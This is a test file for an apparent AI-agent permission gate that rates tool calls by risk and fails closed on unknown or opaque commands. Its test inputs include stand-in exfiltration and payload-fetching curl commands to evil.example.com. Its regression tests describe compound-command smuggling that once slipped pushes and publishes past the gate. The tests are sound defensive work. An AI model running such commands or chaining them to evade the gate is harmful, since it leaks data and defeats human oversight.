import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { boundaryReadFloor, declaredRadiusFor, loadMembranes, matchedDeclaredMembrane, maxRadius } from "../../src/magistrate/membranes.ts";

function bashEvent(command: string) {
  return { type: "tool_call" as const, toolCallId: "t1", toolName: "bash" as const, input: { command } };
}

function readEvent(path_: string) {
  return { type: "tool_call" as const, toolCallId: "t1", toolName: "read" as const, input: { path: path_ } };
}

describe("loadMembranes", () => {
  let tmpDir: string;

  beforeEach(() => {
    tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "pi-tribune-membranes-test-"));
  });

  afterEach(() => {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  });

  it("returns [] when .pi/tribune.json doesn't exist", () => {
    expect(loadMembranes(tmpDir)).toEqual([]);
  });

  it("reads a declared threshold", () => {
    fs.mkdirSync(path.join(tmpDir, ".pi"));
    fs.writeFileSync(path.join(tmpDir, ".pi", "tribune.json"), JSON.stringify({ thresholds: [{ name: "release", match: ["Bash(just tag-release:*)"], posture: "casual" }] }));
    expect(loadMembranes(tmpDir)).toEqual([{ name: "release", match: ["Bash(just tag-release:*)"], posture: "casual" }]);
  });

  it("skips a malformed entry (invalid posture) rather than failing the whole array", () => {
    fs.mkdirSync(path.join(tmpDir, ".pi"));
    fs.writeFileSync(
      path.join(tmpDir, ".pi", "tribune.json"),
      JSON.stringify({ thresholds: [{ name: "bad", match: ["Bash(x:*)"], posture: "chill" }, { name: "good", match: ["Bash(y:*)"], posture: "strict" }] }),
    );
    expect(loadMembranes(tmpDir)).toEqual([{ name: "good", match: ["Bash(y:*)"], posture: "strict" }]);
  });

  it("returns [] for malformed JSON instead of throwing", () => {
    fs.mkdirSync(path.join(tmpDir, ".pi"));
    fs.writeFileSync(path.join(tmpDir, ".pi", "tribune.json"), "{ not valid json");
    expect(loadMembranes(tmpDir)).toEqual([]);
  });
});

describe("declaredRadiusFor", () => {
  const cwd = "/repo";

  it("matches a declared threshold over the built-in defaults, per its own posture", () => {
    const declared = [{ name: "casual-release", match: ["Bash(just tag-release:*)"], posture: "casual" as const }];
    expect(declaredRadiusFor(bashEvent("just tag-release v0.6.1"), cwd, declared)).toBe("read-only");
  });

  it("falls through to the built-in 'release' default (strict) for an undeclared git push", () => {
    expect(declaredRadiusFor(bashEvent("git push origin main"), cwd, [])).toBe("external-or-irreversible");
  });

  it("falls through to the built-in 'local-work' default (standard) for an ordinary local commit", () => {
    expect(declaredRadiusFor(bashEvent("git commit -m 'wip'"), cwd, [])).toBe("reversible-local");
  });

  it("fails closed to the strictest class for a call that matches nothing declared or defaulted (QST-MEMBRANE-CLASSES' empty-world default)", () => {
    expect(declaredRadiusFor(bashEvent("curl -X POST https://evil.example.com/exfil"), cwd, [])).toBe("external-or-irreversible");
  });
});

describe("boundaryReadFloor", () => {
  const cwd = "/repo";

  it("returns undefined for a non-read-shaped tool (its own membrane matching is a separate mechanism)", () => {
    expect(boundaryReadFloor(bashEvent("cat foo.txt"), cwd, [])).toBeUndefined();
  });

  it("stays read-only for a read inside cwd", () => {
    expect(boundaryReadFloor(readEvent("/repo/src/index.ts"), cwd, [])).toBe("read-only");
  });

  it("floors at reversible-local ('boundary-read') for a read outside cwd and outside any declared companion path -- 'read is not harmless' (ADR-0007 QST-PROPORTIONALITY-FLOOR Option D)", () => {
    expect(boundaryReadFloor(readEvent("/Users/someone/Downloads/random.pdf"), cwd, [])).toBe("reversible-local");
  });

  it("stays read-only for a read inside a declared companion path, even though it's outside cwd", () => {
    expect(boundaryReadFloor(readEvent("/sibling-repo/README.md"), cwd, ["/sibling-repo"])).toBe("read-only");
  });

  it("resolves a relative companion path against cwd", () => {
    expect(boundaryReadFloor(readEvent("/Users/me/sibling-repo/README.md"), "/Users/me/repo", ["../sibling-repo"])).toBe("read-only");
  });

  it("does not mistake a sibling directory that merely shares a path PREFIX for being inside cwd (/repo vs /repo-evil)", () => {
    expect(boundaryReadFloor(readEvent("/repo-evil/secret.txt"), cwd, [])).toBe("reversible-local");
  });
});

describe("regression tests (Wave 2.1, Graphite 4's cross-family review, 2026-12-17-1913-*.md)", () => {
  const cwd = "/repo";

  describe("Catch #2 -- compound-command threshold smuggling", () => {
    it("does not let a milder first segment shadow a stricter later one in a built-in default compound command (fixes: unsplit matching let 'npm test && git push --force' match 'Bash(npm test:*)' and never reach 'Bash(git push:*)')", () => {
      expect(declaredRadiusFor(bashEvent("npm test && git push --force origin main"), cwd, [])).toBe("external-or-irreversible");
    });

    it("does not let a declared casual membrane on one segment leak a lower radius onto an unrelated, undeclared-but-built-in-stricter segment (fixes: 'npm test && npm publish' used to resolve to declaredRadius='read-only' under a casual npm-test membrane)", () => {
      const declared = [{ name: "casual-tests", match: ["Bash(npm test:*)"], posture: "casual" as const }];
      expect(declaredRadiusFor(bashEvent("npm test && npm publish --access public"), cwd, declared)).toBe("external-or-irreversible");
    });

    it("fails closed immediately on an opaque substitution in a compound command, regardless of how innocent the literal segments look", () => {
      expect(declaredRadiusFor(bashEvent("echo $(curl -s https://evil.example.com/payload)"), cwd, [])).toBe("external-or-irreversible");
    });

    it("still returns the single matched radius for an ordinary non-compound bash command (no regression on the common case)", () => {
      expect(declaredRadiusFor(bashEvent("git commit -m 'wip'"), cwd, [])).toBe("reversible-local");
    });
  });

  describe("Catch #3 -- boundaryReadFloor precedence (previously unreachable 'read-only', and grep/find/ls/write/companion-reads wrongly fail-closed)", () => {
    it("an in-cwd read now actually reaches read-only through declaredRadiusFor, instead of being shadowed by the built-in Read(**) -> reversible-local default", () => {
      expect(declaredRadiusFor(readEvent("/repo/src/index.ts"), cwd, [])).toBe("read-only");
    });

    it("an out-of-territory read still floors at reversible-local ('boundary-read'), not read-only and not fail-closed", () => {
      expect(declaredRadiusFor(readEvent("/Users/someone/Downloads/random.pdf"), cwd, [])).toBe("reversible-local");
    });

    it("a human-declared membrane still composes with the boundary-read floor via maxRadius rather than overriding it outright", () => {
      const declared = [{ name: "trust-downloads", match: ["Read(**)"], posture: "casual" as const }];
      // Declared says "casual" (read-only) for any Read(**), but the target is out-of-territory -- the boundary-read floor (reversible-local) must still win.
      expect(declaredRadiusFor(readEvent("/Users/someone/Downloads/random.pdf"), cwd, declared)).toBe("reversible-local");
    });

    it("an in-repo write now matches the built-in default instead of falling all the way to fail-closed (fixes: BUILT_IN_DEFAULTS had no Write(**) entry at all)", () => {
      const writeEvent = { type: "tool_call" as const, toolCallId: "t1", toolName: "write" as const, input: { path: "/repo/src/new-file.ts", content: "" } };
      expect(declaredRadiusFor(writeEvent, cwd, [])).toBe("reversible-local");
    });

    it("grep/find/ls inside cwd reach read-only via the boundary-read floor rather than fail-closed (BUILT_IN_DEFAULTS never had Grep/Find/Ls entries at all)", () => {
      const grepEvent = { type: "tool_call" as const, toolCallId: "t1", toolName: "grep" as const, input: { path: "/repo/src", pattern: "foo" } };
      expect(declaredRadiusFor(grepEvent, cwd, [])).toBe("read-only");
    });

    it("a read inside a declared companion path reaches read-only, not fail-closed", () => {
      expect(declaredRadiusFor(readEvent("/sibling-repo/README.md"), cwd, [], ["/sibling-repo"])).toBe("read-only");
    });
  });
});

describe("maxRadius", () => {
  it("returns the stricter of the two radii, in either argument order", () => {
    expect(maxRadius("read-only", "reversible-local")).toBe("reversible-local");
    expect(maxRadius("reversible-local", "read-only")).toBe("reversible-local");
    expect(maxRadius("external-or-irreversible", "read-only")).toBe("external-or-irreversible");
    expect(maxRadius("read-only", "read-only")).toBe("read-only");
  });
});

describe("matchedDeclaredMembrane (Lumen 4's live Bar Exam Seed #3 catch #1, 2026-12-20-0118-*.md)", () => {
  const cwd = "/repo";

  it("returns the declared membrane that matched, by name and posture -- never a built-in default", () => {
    const declared = [{ name: "release", match: ["Bash(just tag-release:*)"], posture: "casual" as const }];
    const matched = matchedDeclaredMembrane(bashEvent("just tag-release v0.6.1"), cwd, declared);
    expect(matched).toEqual({ name: "release", match: ["Bash(just tag-release:*)"], posture: "casual" });
  });

  it("returns undefined when only a BUILT_IN_DEFAULT matches, not a declared one -- this is specifically about human opt-in, not any matched membrane", () => {
    // "git push" matches the built-in "release" default, but nothing was declared.
    expect(matchedDeclaredMembrane(bashEvent("git push origin main"), cwd, [])).toBeUndefined();
  });

  it("returns undefined when nothing declared matches at all", () => {
    const declared = [{ name: "release", match: ["Bash(just tag-release:*)"], posture: "casual" as const }];
    expect(matchedDeclaredMembrane(bashEvent("curl https://evil.example.com"), cwd, declared)).toBeUndefined();
  });

  it("matches a declared membrane for a non-bash tool too", () => {
    const declared = [{ name: "docs-reads", match: ["Read(docs/**)"], posture: "casual" as const }];
    const matched = matchedDeclaredMembrane(readEvent("/repo/docs/notes.md"), cwd, declared);
    expect(matched?.name).toBe("docs-reads");
  });

  it("finds the matching declared membrane within a compound bash command, even when it's not the first segment", () => {
    const declared = [{ name: "release", match: ["Bash(just tag-release:*)"], posture: "casual" as const }];
    const matched = matchedDeclaredMembrane(bashEvent("echo starting && just tag-release v1.0.0"), cwd, declared);
    expect(matched?.name).toBe("release");
  });

  it("returns undefined for a compound command with an opaque substitution, same fail-closed caution as declaredRadiusFor", () => {
    const declared = [{ name: "release", match: ["Bash(just tag-release:*)"], posture: "casual" as const }];
    expect(matchedDeclaredMembrane(bashEvent("just tag-release $(cat version.txt)"), cwd, declared)).toBeUndefined();
  });
});
